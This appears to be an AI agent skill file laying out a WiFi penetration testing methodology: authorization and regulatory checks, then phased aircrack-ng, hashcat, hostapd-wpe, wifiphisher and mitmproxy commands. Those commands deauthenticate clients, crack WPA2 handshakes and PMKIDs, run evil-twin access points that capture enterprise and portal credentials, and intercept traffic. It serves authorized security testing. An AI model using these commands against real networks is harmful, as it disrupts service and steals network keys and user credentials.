---
name: wireless-testing-methodology
description: >
  WiFi penetration testing methodology, pre-engagement (regulatory compliance,
  authorization), WPA2/WPA3 assessment, evil twin attacks, rogue AP detection,
  802.1X testing, wireless IDS evasion, aircrack-ng suite workflow. Use when
  performing wireless network penetration testing.
---

# Wireless Testing Methodology

## Purpose

Provide a structured methodology for WiFi penetration testing covering
WPA2 Personal and Enterprise, WPA3, rogue access point attacks, 802.1X
bypass techniques, and wireless infrastructure assessment. Includes
regulatory considerations, aircrack-ng suite workflows, and detection
evasion techniques.

## Prerequisites

- Wireless adapter supporting monitor mode and packet injection:
  - Recommended chipsets: Atheros AR9271, Realtek RTL8812AU, Intel AX200
  - Verify: `airmon-ng check` and `aireplay-ng --test wlan0`
- Software tools:
  - aircrack-ng suite (airmon-ng, airodump-ng, aireplay-ng, aircrack-ng)
  - hostapd-wpe (802.1X testing)
  - bettercap (MITM and evil twin)
  - hcxdumptool, hcxpcapngtool (PMKID capture)
  - hashcat (offline cracking)
  - Wireshark (packet analysis)
  - wifite2 (automated WiFi attacks)
- Written authorization specifying:
  - SSIDs/BSSIDs in scope
  - Physical locations authorized for testing
  - Client deauthentication permitted (yes/no)
  - Time windows for testing
- Understanding of local wireless regulations (FCC Part 15, ETSI, etc.)

## Core Workflow

### Phase 1 -- Pre-Engagement and Regulatory Compliance

Wireless testing has additional legal requirements beyond standard pentests.

**Regulatory considerations:**
```
- Operating on unauthorized frequencies is illegal in most jurisdictions
- Transmit power must comply with local regulations
- Jamming or interfering with emergency communications is a federal crime
- Client deauthentication may affect non-target users
- Testing must be confined to authorized physical locations
- Document regulatory compliance in the scope document
```

**Authorization checklist:**
- [ ] Written authorization obtained (specifies wireless scope)
- [ ] Target SSIDs and BSSIDs documented
- [ ] Physical testing boundaries defined
- [ ] Deauthentication explicitly authorized
- [ ] Testing time windows established
- [ ] Regulatory compliance verified for testing location
- [ ] Emergency stop procedure defined
- [ ] Non-target wireless networks identified (exclusion list)

### Phase 2 -- Wireless Reconnaissance

Discover and profile wireless networks in scope.

```bash
# Enable monitor mode
sudo airmon-ng check kill
sudo airmon-ng start wlan0
# Adapter is now wlan0mon

# Passive scanning - discover all networks
sudo airodump-ng wlan0mon --band abg -w scan-results

# Output columns:
# BSSID  PWR  Beacons  #Data  CH  MB  ENC  CIPHER  AUTH  ESSID
# Target identification:
# - Match ESSID and BSSID to scope document
# - Note encryption type (WPA2, WPA3, WEP, Open)
# - Note channel and signal strength
# - Identify client devices (STATION column)

# Focused scan on target network
sudo airodump-ng wlan0mon -c 6 --bssid AA:BB:CC:DD:EE:FF -w target-capture

# Identify hidden SSIDs
# Deauthenticate a connected client to capture probe request
sudo aireplay-ng -0 1 -a AA:BB:CC:DD:EE:FF -c CLIENT_MAC wlan0mon
# Hidden SSID will appear in airodump-ng output

# Detect wireless security mechanisms
# Look for: WPA2-PSK, WPA2-Enterprise (EAP), WPA3-SAE, 802.1X
# Check for management frame protection (MFP/PMF)

# Map physical coverage area
# Walk-test with airodump-ng to identify signal boundaries
# Document dead zones and areas of overlap with neighboring networks
```

### Phase 3 -- WPA2-Personal (PSK) Assessment

Test WPA2-PSK networks for password strength.

**Method 1: 4-Way Handshake Capture**
```bash
# Capture handshake by waiting for client connection
sudo airodump-ng -c 6 --bssid AA:BB:CC:DD:EE:FF -w handshake wlan0mon

# Accelerate by deauthenticating a client (if authorized)
sudo aireplay-ng -0 5 -a AA:BB:CC:DD:EE:FF -c CLIENT_MAC wlan0mon

# Verify handshake capture
aircrack-ng handshake-01.cap
# Should show "1 handshake" for the target BSSID

# Crack with wordlist
aircrack-ng -w /usr/share/wordlists/rockyou.txt handshake-01.cap

# Crack with hashcat (GPU-accelerated)
# Convert capture to hashcat format
hcxpcapngtool -o hash.hc22000 handshake-01.cap
hashcat -m 22000 hash.hc22000 /usr/share/wordlists/rockyou.txt

# Rule-based cracking
hashcat -m 22000 hash.hc22000 wordlist.txt -r rules/best64.rule
```

**Method 2: PMKID Attack (clientless)**
```bash
# Capture PMKID from AP (no client needed)
sudo hcxdumptool -i wlan0mon --enable_status=1 -o pmkid.pcapng \
    --filterlist_ap=AA:BB:CC:DD:EE:FF --filtermode=2

# Convert to hashcat format
hcxpcapngtool -o pmkid.hc22000 pmkid.pcapng

# Crack
hashcat -m 22000 pmkid.hc22000 /usr/share/wordlists/rockyou.txt
```

### Phase 4 -- WPA2-Enterprise (802.1X) Assessment

Test enterprise wireless authentication.

```bash
# Identify EAP type in use
# Capture authentication exchange in Wireshark
# Filter: eapol || eap
# Common EAP types: PEAP, EAP-TLS, EAP-TTLS, EAP-FAST

# Evil Twin with credential capture (hostapd-wpe)
# Create configuration file
cat > hostapd-wpe.conf << 'EOF'
interface=wlan1
ssid=CorpWiFi
channel=6
hw_mode=g
wpa=2
wpa_key_mgmt=WPA-EAP
wpa_pairwise=CCMP
ieee8021x=1
eap_server=1
eap_user_file=/etc/hostapd-wpe/hostapd-wpe.eap_user
server_cert=/etc/hostapd-wpe/certs/server.pem
private_key=/etc/hostapd-wpe/certs/server.key
EOF

# Launch evil twin AP
sudo hostapd-wpe hostapd-wpe.conf
# Captured credentials appear in hostapd-wpe output
# Challenge/response hashes can be cracked offline

# Crack captured MSCHAP challenge/response
# Format: username:::challenge:response
asleap -C CHALLENGE -R RESPONSE -W /usr/share/wordlists/rockyou.txt
hashcat -m 5500 hash.txt /usr/share/wordlists/rockyou.txt

# Test certificate validation
# If clients accept the evil twin's certificate without warning,
# the organization has not properly configured certificate validation
# This is a finding: clients must validate server certificate
```

### Phase 5 -- WPA3 Assessment

Test WPA3-SAE (Simultaneous Authentication of Equals) networks.

```bash
# WPA3-SAE is resistant to offline dictionary attacks
# Test for transition mode vulnerabilities
# Many deployments use WPA3-Transition (WPA2+WPA3 simultaneously)

# Downgrade attack in transition mode
# Force client to connect via WPA2 instead of WPA3
# Create WPA2-only evil twin with same SSID
# Clients configured for transition may fall back to WPA2

# Test SAE group negotiation
# Verify the AP rejects weak groups

# Side-channel attacks (Dragonblood)
# Test for CVE-2019-9494, CVE-2019-9495 (timing and cache attacks)
# These require specific conditions and are more relevant for research

# WPA3-Enterprise (192-bit mode) testing
# Verify use of GCMP-256 and HMAC-SHA384
# Check certificate-based mutual authentication
```

### Phase 6 -- Evil Twin and Rogue AP Attacks

Test client resilience to rogue access points.

```bash
# Basic evil twin with bettercap
sudo bettercap -iface wlan0mon
# Within bettercap:
# wifi.recon on
# wifi.ap  # Start evil twin

# Captive portal evil twin
# Use eaphammer or wifiphisher for credential capture
sudo wifiphisher -i wlan0mon -e "TargetSSID" \
    --known-beacons -p firmware-upgrade

# Evil twin with traffic interception
# Once clients connect to your AP:
# 1. Run DHCP server
# 2. Enable IP forwarding
# 3. Intercept traffic with mitmproxy
sudo sysctl -w net.ipv4.ip_forward=1
sudo iptables -t nat -A PREROUTING -p tcp --dport 80 -j REDIRECT --to-port 8080
mitmproxy --mode transparent --listen-port 8080

# Karma/MANA attack
# Respond to all probe requests regardless of SSID
# Captures clients looking for known networks
```

### Phase 7 -- Infrastructure Assessment

Test wireless infrastructure configuration.

```bash
# Check for rogue APs on the network
sudo airodump-ng wlan0mon --band abg
# Compare discovered APs against authorized AP inventory
# Unauthorized APs = rogue AP finding

# Test wireless IDS detection
# Verify the organization detects:
# - Rogue APs
# - Evil twin attacks
# - Deauthentication floods
# - Client associations to unauthorized APs

# Test VLAN assignment
# Connect to wireless network and verify VLAN isolation
# Attempt to reach resources on other VLANs
nmap -sn MANAGEMENT_VLAN_RANGE

# Test guest network isolation
# Connect to guest WiFi
# Attempt to reach internal resources
# Test client-to-client isolation on guest network
arp-scan -l  # Can you see other guest clients?

# Test AP management interfaces
# Check for default credentials on AP management
# Check for HTTP (non-HTTPS) management access
# Check for SNMP with default community strings
snmpwalk -v2c -c public AP_IP system
```

## Quick Reference

| Attack Type             | Tool                    | Target              | Condition Required |
|-------------------------|-------------------------|---------------------|--------------------|
| WPA2-PSK Handshake      | airodump-ng + aircrack  | PSK networks        | Client connected   |
| PMKID Capture           | hcxdumptool + hashcat   | PSK networks        | None (clientless)  |
| WPA2-Enterprise EvilTwin| hostapd-wpe             | 802.1X networks     | Client nearby      |
| Deauthentication        | aireplay-ng             | All WiFi            | Authorization      |
| Evil Twin Portal        | wifiphisher             | Any SSID            | Clients nearby     |
| WPA3 Downgrade          | Custom evil twin        | Transition mode     | WPA2 fallback      |
| Rogue AP Detection      | airodump-ng             | Infrastructure      | Monitor mode       |
| VLAN Hopping            | nmap, arp-scan          | Segmentation        | Network access     |

| Encryption  | Offline Attack? | Best Attack Method              | Cracking Tool    |
|-------------|-----------------|----------------------------------|------------------|
| WEP         | Yes             | IV collection + statistical      | aircrack-ng      |
| WPA2-PSK    | Yes             | Handshake/PMKID capture + crack  | hashcat          |
| WPA2-Ent    | Partial         | Evil twin + challenge capture    | hashcat/asleap   |
| WPA3-SAE    | No              | Downgrade (transition mode only) | N/A              |
| WPA3-Ent    | No              | Certificate/config misconfiguration | N/A           |

## Constraints

- Deauthentication attacks affect all clients, not just test clients
- Get explicit authorization for deauth attacks; they cause service disruption
- Evil twin attacks may attract non-target users; monitor and disconnect them
- Wireless testing must be performed on-site within authorized physical boundaries
- Comply with all local radio frequency regulations
- Do not exceed maximum allowed transmit power
- Do not test on frequencies or channels not authorized for your region
- Stop immediately if emergency communication interference is suspected
- Document channel, power level, and physical location for all testing
- Remove all rogue APs and restore original configurations after testing
